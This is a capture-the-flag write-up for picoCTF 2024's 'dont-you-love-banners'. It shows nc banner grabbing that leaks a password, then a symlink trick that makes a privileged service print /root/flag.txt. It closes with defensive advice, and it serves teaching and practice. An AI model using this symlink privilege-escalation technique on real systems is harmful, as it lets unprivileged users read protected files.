# dont-you-love-banners

## Overview

This is a **Medium General Skills** challenge from **picoCTF 2024**, made by *Loic Shema and syreal*.

The description is short: "Can you abuse the banner?"

The instance gives two ports:

- one service leaks information in its banner,
- one service asks a few questions and then opens a shell as the user `player`.

The flag is in `/root`, so you need a way to read a root file.

## Goal

Use leaked information to log in, then abuse the login banner to read a root file.

## Tools Used

| Tool | What it does |
| --- | --- |
| `nc` | Connects to the two services. |
| `ssh`-style banner | Shows a version string and, here, a password. |
| `ln -s` | Creates a symbolic link. |

## Important Concepts

- **Banner grabbing:** reading the greeting that a service sends when you connect.
- **Information leak:** a banner can show a version, a hostname, or a password.
- **Symbolic link (symlink):** a file that points to another file. Reading the link reads the target.
- **Privilege boundary:** a program that runs as root can read root files, even when the file is a symlink you created.

## Step-by-Step Explanation

![The dont-you-love-banners challenge page](images/challenge-overview.png)

### Step 1: Read the leaking banner

```bash
nc <host> <leak-port>
```

```text
SSH-2.0-OpenSSH_9.6p1 My_Passw@rd_@1234
```

The banner leaks the password `My_Passw@rd_@1234`.

### Step 2: Answer the questions

```bash
nc <host> <app-port>
```

```text
what is the password?              -> My_Passw@rd_@1234
What is the top cyber security conference in the world?   -> DEF CON
the first hacker ever was known for phreaking..., who was it?  -> John Draper
```

After the answers you get a shell:

```text
player@challenge:~$
```

### Step 3: Look around

```bash
ls -la
cat banner
cat text
```

```text
-rw-r--r-- 1 player player 114 ... banner
-rw-r--r-- 1 root   root    13 ... text
```

- `banner` is the welcome text that the service prints when you connect.
- `text` contains `keep digging`.
- `/root/flag.txt` is root-only and `sudo` is not installed.

### Step 4: Abuse the banner

The service prints `banner` at connection time with enough privilege to read root files. Replace the banner with a link to the flag:

```bash
rm -f banner
ln -s /root/flag.txt banner
ls -la banner
```

```text
lrwxrwxrwx ... banner -> /root/flag.txt
```

### Step 5: Reconnect

```bash
nc <host> <app-port>
```

```text
academy{b4nn3r_gr4bb1n9_su((3sfu11y_d3ce8df1}

what is the password?
```

The welcome banner is now the contents of `/root/flag.txt`.

## Result

```text
academy{b4nn3r_gr4bb1n9_su((3sfu11y_d3ce8df1}
```

## What We Learned

- Banners can leak secrets.
- A file that a privileged service reads can be a privilege boundary, even if you only control its name.
- Symlinks are followed by most file reads. If the reader has more rights than you, your link can read more than you.
- Defenders should not read user-controlled files with elevated rights, and should never trust a path inside a user's home.

## Defensive Note

Use a fixed, root-owned banner path. Do not follow symlinks for privileged reads (`O_NOFOLLOW`), and drop privileges before reading user files.
